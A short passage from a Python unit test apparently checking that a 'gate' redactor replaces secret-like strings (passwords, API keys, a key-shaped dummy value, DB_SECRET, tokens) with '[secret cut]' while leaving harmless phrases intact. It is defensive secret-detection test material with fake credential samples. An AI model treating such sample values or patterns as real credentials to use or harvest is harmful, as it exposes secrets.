            self.fail("a pattern does not end")
        self.assertEqual((r.returncode, r.stderr), (0, ""))

    def test_what_is_cut(self):
        g = gate()
        for said in ("password: x", "Password = y9", '"api_key": "abc123"', "api-key='q'", "AIza" + "Sy0" * 11, "DB_SECRET=zz", "token: 1"):
            self.assertIn("[secret cut]", g.redact(said), said)
        for said in ("the password was not asked", "zig build test"):
            self.assertEqual(g.redact(said), said)


if __name__ == "__main__":
    unittest.main()
